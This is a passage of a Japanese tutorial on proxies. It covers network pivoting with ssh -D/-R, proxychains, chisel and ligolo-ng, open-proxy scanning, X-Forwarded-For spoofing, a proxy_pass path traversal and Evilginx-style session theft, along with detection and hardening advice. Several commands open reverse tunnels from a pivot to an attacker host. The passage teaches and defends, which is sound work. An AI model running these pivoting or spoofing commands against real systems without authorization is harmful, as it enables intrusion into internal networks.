VpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSIzMDMiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjMuIOWGhemDqOODjeODg+ODiOODr+ODvOOCr+OBi+OCieaOpee2muOBmTwvdGV4dD4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSIzMjYiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPuOCizwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMzUzIiB4Mj0iNDU0LjY2NyIgeTI9IjM1MyIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMjU5LjQ5MyIgeT0iMzc3IiB3aWR0aD0iMjE5LjY4MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIzNjkuMzMzIiB5PSIzOTkiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIOODlOODnOODg+ODiOOBq+W/nOetlOOBmeOCizwvdGV4dD4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjQyNiIgeDI9IjI4NCIgeTI9IjQyNiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iNzEuMTk1OSIgeT0iNDUwIiB3aWR0aD0iMjM4Ljk0MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSI0NzIiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjUuIOW/nOetlOOBjOODiOODs+ODjeODq+OCkuaIu+OCizwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iNDk5IiB4Mj0iMTA1LjMzMyIgeTI9IjQ5OSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTAxLjMzMyIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+5pS75pKD6ICFPC90ZXh0PgogIDxyZWN0IHg9IjE5OC42NjciIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj7jg5Tjg5zjg4Pjg4g8L3RleHQ+CiAgPHJlY3QgeD0iMzc3LjMzMyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0NTguNjY3IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj7lhoXpg6jjgrXjg7zjg5Djg7w8L3RleHQ+Cjwvc3ZnPgo=)

### ssh -D：既にあるもので作るSOCKSプロキシ

ピボットに[SSH](/ja/articles/ssh/)でアクセスできるなら、何もアップロードする必要はありません。

```bash
# シェルを開かずに、自分のコンピューターのポート1080にSOCKSプロキシを作る
ssh -D 1080 -N -f james@10.10.14.20
# 検証：内部ページがピボット経由で届く
curl --socks5-hostname 127.0.0.1:1080 http://172.16.5.10/
```

`-D` でプロキシが作られ、`-N` はコマンドを実行せず、`-f` はSSHをバックグラウンドに送ります。マシン上で既に開いているSOCKSを見つけた場合は、1080番ポートのガイドから始めてください。ピボットは外へ出られるのに、あなたからは入れない場合は、逆向きに行います:

```bash
# ピボットから：SOCKSプロキシが攻撃者のマシン上で開く
ssh -R 1080 -N -f james@10.10.14.5
```

`-R` の後にポート番号だけを指定すると、SSHがSOCKSとして動きます。ポートはあなたのマシンで開き、接続はピボットから発信されます。専用に作ったアカウントを使ってください。そのピボットは、あなたのマシンに入れる鍵を握ることになります。

### proxychains：プロキシを知らないプログラムも通す

Proxychainsは、プログラムの接続を横取りして、プロキシに送ります。`/etc/proxychains4.conf` の末尾に自分のプロキシを書き、例の行を削除してください:

```ini
[ProxyList]
socks5 127.0.0.1 1080
```

```bash
# ピボット経由の3ポートの完全スキャン
proxychains4 nmap -sT -Pn -n -p 22,80,443 172.16.5.10
```

今回の検証環境で、proxychains 4.17とNmap 7.94を使うと:

```text
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.5.10:80  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.5.10:443 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.5.10:22 <--socket error or timeout!

PORT    STATE  SERVICE
22/tcp  closed ssh
80/tcp  open   http
443/tcp closed https
```

よくうまくいかない点:

- **SYNスキャン（`-sS`）**: 通りません。パケットを自前で組み立てるので、プロキシを迂回します。今回の検証では `failed to determine route` という応答でした。代わりに `-sT` を使ってください。
- **PingとUDP**: proxychainsが運ぶのはTCPだけです。`-Pn` が必要で、そうしないとホストは停止しているように見えます。
- **閉じているポートとフィルタされたポート**: その違いは当てにしないでください。プロキシ経由では2つが区別できなくなります。
- **静的にコンパイルされたプログラム**（Goで書かれたものなど多く）はproxychainsを無視します。プロキシ用のオプションを探してください。
- **遅さ**: ポート数を絞るか、スキャナをピボットに置いてください。

### chisel：HTTPの中のSOCKS

Chiselは、クライアントとサーバーの両方になれる1つのプログラムです。トンネルはWeb接続の中を通るため、ピボットからブラウザ用のポートにしか出られないときに便利です。

```bash
# 攻撃者：ピボットを待ち、逆方向のトンネルを受け付ける
chisel server -p 8000 --reverse --auth user:ChangeMe
# ピボット：外へ接続し、攻撃者のマシン上にSOCKSを開く
chisel client --auth user:ChangeMe 10.10.14.5:8000 R:socks
```

サーバーは、`R:127.0.0.1:1080=>socks: Listening` で終わる行で起動したことを確認します。そこから先は、curlとproxychainsを先ほどと同じように使えます。`--auth` がないと、あなたのポートを見つけた誰もがそのサーバーを使えてしまいます。必ず設定してください。TLSがないと、最初のリクエストはネットワーク上で読めてしまい、その中には `chisel-v3` という文字列が含まれています。

### ligolo-ng：プロキシの代わりにルート

Ligolo-ngはSOCKSを使いません。自分のコンピューターに仮想ネットワークアダプターを作ります。内部ネットワークがルートになるので、プログラムはproxychainsなしで動きます。

```bash
# 攻撃者：自分で作った証明書でサーバーを起動する
sudo ./proxy -selfcert
# ピボット：接続する。管理者権限は不要
./agent -connect 10.10.14.5:11601 -accept-fingerprint CERTIFICATE_FINGERPRINT
```

証明書の指紋は、サーバーのコンソールで `certificate_fingerprint` を実行すると表示されます。その後、同じコンソールで:

```text
session
interface_create --name ligolo
interface_add_route --name ligolo --route 172.16.5.0/24
tunnel_start --tun ligolo
```

今回の検証では、`nmap -sS` はproxychainsでのスキャンと同じ結果を、より短い時間で出しました。ただし、サーバーはネットワークアダプターを作る必要があるため、**あなたの**コンピューターで管理者権限が必要です。起動時にも、証明書の既定の名前 `ligolo` は、防御側にとってのヒントになると警告されます。

### どれを使うか

| ツール | ピボットへの配置 | `nmap -sS`は使えるか？ | 向いている場面 |
| --- | --- | --- | --- |
| `ssh -D` | なし | いいえ | SSHの鍵かパスワードをすでに持っている |
| chisel | ファイル1つ | いいえ | Webトラフィックでしか出られない |
| ligolo-ng | ファイル1つ | はい | 大きなネットワーク、多くのツール、長いテスト |

複数の踏み台を順番に経由する完全な方法は、ピボッティングのガイドにあります。

## オープンプロキシを見つける

**オープンプロキシ**は、誰からのリクエストでも受け付けます。内部ネットワークに片足を置くマシン上にあれば、すぐに使えるピボットです。エクスプロイトは不要で、頼むだけで済みます。確認すべきポートは、`3128`（Squid）、`8080`、`8888`、および`1080`（SOCKS）です。

```bash
# 許可されたネットワーク内のプロキシを探す
nmap -sV -p 1080,3128,8080,8888 10.10.14.0/24
# プロキシが本当に内部アドレスを開くか確認する
nmap -Pn -p 8080 --script http-open-proxy --script-args proxy.url=http://172.16.5.10/,proxy.pattern=intranet 10.10.14.20
# 同じテストを手作業で行う
curl -i -x http://10.10.14.20:8080 http://172.16.5.10/
```

今回の検証では、Nmapは`Potentially OPEN proxy`と応答し、`curl` は内部のページを表示しました。引数は重要です。引数がないと、スクリプトはインターネット上のサイトへの到達を試みるだけで、内部にしか届かないプロキシに気づかないことがあります。

報告書には、到達できたものを書いてください。管理パネル、プロキシのマシンの `127.0.0.1` で待ち受けているサービス、クラウドのアドレスなどです。これはSSRF（サーバーをだまして代わりにリクエストを送らせる攻撃）と同じ被害です。Squidには独自のガイドがあります: 3128番ポート。

## リバースプロキシ：何のためのもので、どう悪用されるか

**リバースプロキシ**はサイトのサーバーの前に置かれます。NginxやHAProxy、Traefik、そしてCloudflareのようなネットワークがこの役割を担います。訪問を受け付け、HTTPSを処理し、リクエストをアプリケーションへ渡します。**Nginx Proxy Manager**は、ブラウザから設定できるパネルで、自宅のサーバーでよく使われています。

問題は、プロキシとアプリケーションが**同じことを理解していないとき**に起こります。

### X-Forwarded-For：別のアドレスを名乗る

プロキシの背後にあるアプリケーションには、常にプロキシのアドレスが見えます。本当のアドレスはヘッダーに書かれて届きますが、そのヘッダーは訪問者も送ることができます。

```bash
# 訪問者は偽のアドレスを名乗る
curl -H 'X-Forwarded-For: 203.0.113.9' http://127.0.0.1:8088/
```

最もよくコピーされるNginxの設定である `$proxy_add_x_forwarded_for` を使った今回の検証では、アプリケーションは次を受け取りました:

```text
X-Forwarded-For: 203.0.113.9, 127.0.0.1
```

偽の値は**先頭**にあり、本物は末尾にあります。先頭を読むアプリケーションはだまされます。試行回数の制限、許可アドレスのリスト、ログを回避できてしまいます。ローカルでのみ応答するパネルで `127.0.0.1` を試してください。

修正方法はこうです。プロキシチェーンの最初のプロキシがヘッダーを**上書き**し、アプリケーションは自分が知っているプロキシだけを信頼します。

```nginx
# 訪問者が書いた値を捨てる
proxy_set_header X-Forwarded-For $remote_addr;
```

### proxy_passの末尾のスラッシュを忘れる

```nginx
# 誤り：/api の後のスラッシュがない
location /api {
    proxy_pass http://127.0.0.1:9000/v1/;
}
```

今回の検証では、`/api../admin` を要求すると、背後のサーバーは `/v1/../admin` を受け取りました。アプリケーションがこの相対パスを解決すると、公開フォルダーを抜け出して `/admin` に到達してしまいます。`location /api/` を使うと、この手は通用しません。

```bash
# --path-as-is は、curlがパスを自動で修正するのを防ぐ
curl --path-as-is http://127.0.0.1:8088/api../admin
```

プロキシとサーバーが、リクエストが**どこで終わるか**の解釈が食い違うと、HTTP request smugglingにつながります。また、古いDNSレコードなどから本当のサーバーのアドレスを見つけた場合、プロキシとその保護を通さずに直接アクセスすることを試せます。だからサーバーは、リバースプロキシからの接続だけを受け付けるべきです。

## Adversary-in-the-middle：セッションを盗むプロキシ

**Adversary-in-the-middle**（AiTM）では、偽サイトはコピーではなく、**本物**のサイトの前に置かれたリバースプロキシです。被害者は本物のページを見て、パスワードを入力し、さらに二要素認証も通ってしまいます。プロキシはセッションCookie、つまりログインがすでに済んでいる証拠を保持します。

![リバースプロキシによるセッションの窃取](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDYzMyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDvooqvlrrPogIUgfCDmlLvmkoPogIXjga7jgrXjgqTjg4ggfCDmnKznianjga7jgrXjgqTjg4gmcXVvdDssICZxdW90OzEgJmd0OyAyIHwg44Oq44Oz44Kv44KS6ZaL44GE44Gm44OR44K544Ov44O844OJ44KS5YWl5Yqb44GZ44KLJnF1b3Q7LCAmcXVvdDshIDIgJmd0OyAzIHwg44OR44K544Ov44O844OJ44KS5pys54mp44Gu44K144Kk44OI44Gr6Lui6YCB44GZ44KLJnF1b3Q7LCAmcXVvdDszICZndDsgMiB8IOS6jOimgee0oOiqjeiovOOBruOCs+ODvOODieOCkuaxguOCgeOCiyZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCDjgrPjg7zjg4njgpLlhaXlipvjgZnjgosmcXVvdDssICZxdW90OyEgMiAmZ3Q7IDMgfCDjgrPjg7zjg4njgpLou6LpgIHjgZnjgosmcXVvdDssICZxdW90OyEgMyAmZ3Q7IDIgfCDjgrvjg4Pjgrfjg6fjg7Pjga5Db29raWXjgYzmlLvmkoPogIXjga7miYvlhYPjgavmrovjgosmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNjMzIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxMDAiIHgyPSIxMDEuMzMzIiB5Mj0iNjIxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjEwMCIgeDI9IjI4MCIgeTI9IjYyMSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iMTAwIiB4Mj0iNDU4LjY2NyIgeTI9IjYyMSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjMyLjY3NTkiIHk9IjExNCIgd2lkdGg9IjMxNS45ODIiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTM2IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiDjg6rjg7Pjgq/jgpLplovjgYTjgabjg5Hjgrnjg6/jg7zjg4njgpLlhaU8L3RleHQ+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTU5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj7lipvjgZnjgos8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxODYiIHgyPSIyNzYiIHkyPSIxODYiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIyMC45NzMiIHk9IjIxMCIgd2lkdGg9IjI5Ni43MjIiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iMjMyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4yLiDjg5Hjgrnjg6/jg7zjg4njgpLmnKznianjga7jgrXjgqTjg4jjgas8L3RleHQ+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iMjU1IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj7ou6LpgIHjgZnjgos8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjI4MiIgeDI9IjQ1NC42NjciIHkyPSIyODIiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjIyMC45NzMiIHk9IjMwNiIgd2lkdGg9IjI5Ni43MjIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iMzI4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiDkuozopoHntKDoqo3oqLzjga7jgrPjg7zjg4njgpLmsYLjgoHjgos8L3RleHQ+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSIzNTUiIHgyPSIyODQiIHkyPSIzNTUiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjkwLjQ1NTkiIHk9IjM3OSIgd2lkdGg9IjIwMC40MjIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iNDAxIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiDjgrPjg7zjg4njgpLlhaXlipvjgZnjgos8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSI0MjgiIHgyPSIyNzYiIHkyPSI0MjgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI2OS4xMjMiIHk9IjQ1MiIgd2lkdGg9IjIwMC40MjIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iNDc0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj41LiDjgrPjg7zjg4njgpLou6LpgIHjgZnjgos8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjUwMSIgeDI9IjQ1NC42NjciIHkyPSI1MDEiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjIyOC4wOTkiIHk9IjUyNSIgd2lkdGg9IjI4Mi40NjkiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iNTQ3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj42LiDjgrvjg4Pjgrfjg6fjg7Pjga5Db29raWXjgYzmlLvmkoM8L3RleHQ+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iNTcwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj7ogIXjga7miYvlhYPjgavmrovjgos8L3RleHQ+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSI1OTciIHgyPSIyODQiIHkyPSI1OTciIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjEwMS4zMzMiIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj7ooqvlrrPogIU8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPuaUu+aSg+iAheOBruOCteOCpDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjgxLjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPuODiDwvdGV4dD4KICA8cmVjdCB4PSIzNzcuMzMzIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj7mnKznianjga7jgrXjgqTjg4g8L3RleHQ+Cjwvc3ZnPgo=)

Microsoftは、Evilginx2を使った、10,000以上の組織を対象とするこの種のキャンペーンを報告しました。盗まれたCookieを使って、攻撃者は再ログインせずにメールに入り、支払いに関する会話に割り込みました。

弱点は1つです。**アドレスバーのアドレスが正しくないこと**です。鍵マークも助けにはなりません。プロキシも有効な証明書を持っているからです。SMSのコードや認証アプリのコードでは防げません。[パスキー](/ja/articles/passkey/)や物理キーなら防げます。登録先のドメインにだけ応答するからです。

許可されたテストでは、事前に対象者、期間、収集したセッションの終了方法を決めておきます。その準備についてはEvilginxのガイドにあります。

## ネットワーク内のプロキシやトンネルを見つける方法

| 兆候 | 考えられるもの | 確認する場所 |
| --- | --- | --- |
| `sshd` が多くの内部ホストへ接続を開く | `ssh -D` | サーバーの接続、SSHのログ |
| 数時間開いたままのWeb接続 | chiselなど | 社内プロキシとファイアウォールのログ |
| `Upgrade: websocket`を含むリクエスト内の`chisel-v3` | TLSのないchisel | IDS、ネットワークキャプチャ |
| 名前が `ligolo`、ポート `11601` の証明書 | 既定値のligolo-ng | TLSのログ |
| 1つのサーバーが多くの内部ポートを試す | ピボット経由のスキャン | 内部ファイアウォール |
| 新しい場所やプロバイダーからのログイン成功、その後メールに奇妙なルール | AiTMで盗まれたCookie | アクセスログ、メール |

名前やポートは1分で変えられます。見るべきは**振る舞い**です。内部のマシンと話す理由のないサーバーが、それを始めることです。

### ピボットからSSHトンネルを見る

```bash
# 確立済みの接続と、それを使っているプログラム
sudo ss -tnp state established
# SSHによるフォワードの試行が失敗、または拒否された
sudo journalctl -u ssh | grep -E "connect_to|refused local port forward"
```

今回の検証では、プロキシの使用中にピボット上で**同じプロセス** `sshd` が2つの接続を持っていました。1つは攻撃者から、もう1つは内部サーバーへの接続でした。

```text
10.10.14.20:22      10.10.14.5:48856 users:(("sshd",pid=19230,fd=4))
172.16.5.1:48920  172.16.5.10:80    users:(("sshd",pid=19230,fd=5))
```

スキャンの後、ピボットのログには閉じられたポートも残っていました:

```text
connect_to 172.16.5.10 port 443: failed.
connect_to 172.16.5.10 port 22: failed.
```

### 経路を塞ぐ

1. SSHのフォワードが不要な場所では、`AllowTcpForwarding no` を `sshd_config` に設定してください。今回の検証では、プロキシは攻撃者のマシン上ではまだ開いていましたが、すべてのリクエストは拒否されてログに残りました。シェルを持つ者は他のものをアップロードできるので、これは壁ではなく障害物です。
2. **外向きの通信を制限してください。** サーバーは、必要なアドレスにだけ到達できるべきです。chiselやligolo-ngは、内側から外へ接続します。
3. **ネットワークを分割**してください。そうすれば、1台のピボットがすべてを見ることはありません。
4. 社内プロキシでは認証を要求し、内部の宛先と`127.0.0.1` を禁止してください。
5. AiTMに対しては、パスキーまたは物理キーを使い、管理された機器からのアクセスだけを許可してください。アカウントが侵害された場合は、**セッションを無効化**してください。パスワードを変えるだけでは不十分なことがあります。

## プロキシについてのよくある質問

### プロキシは設定しておくべきですか?

自宅では、無効のままで構いません。使うものがなければ、何も失うことはありません。会社では、管理者が設定したままにしておいてください。Windowsの**設定を自動的に検出する**オプションは別物で、プロキシを使っているという意味ではありません。

### プロキシの利用は合法ですか?

プロキシは普通のネットワークツールです。Windowsにも設定画面があるほどです。大事なのは何に使うかです。日本では、不正アクセス禁止法により、権限なく他人のシステムに入ることは、プロキシを10個経由しても禁止されています。具体的な場合は弁護士に相談してください。プロキシの運営者がログを残している場合、それがあなたにつながることがあります。

### プロキシの設定はどこで確認できますか?

デバイスのネットワーク設定と、Firefoxの設定を確認してください。両者は違うことがあります。次に、IPアドレスを表示するサイトを使い、パソコンのブラウザと、モバイル通信にしたスマートフォンとで公開IPアドレスを比べてください。透過プロキシは設定に表示されません。手がかりとして、有名サイトの証明書が公的な認証局ではなく、あなたの会社によって発行されていることがあります。

## 出典

- [MDN: プロキシサーバーとトンネル](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Proxy_servers_and_tunneling)
- [Microsoft: Windowsでプロキシサーバーを使用する（他のOSの公式ページも掲載）](https://support.microsoft.com/ja-jp/windows/usare-un-server-proxy-in-windows-03096c53-0554-4ffe-b6ab-8b1deee8dae1)
- [mitmproxy: 証明書、モード、オプション](https://docs.mitmproxy.org/stable/concepts/certificates/)
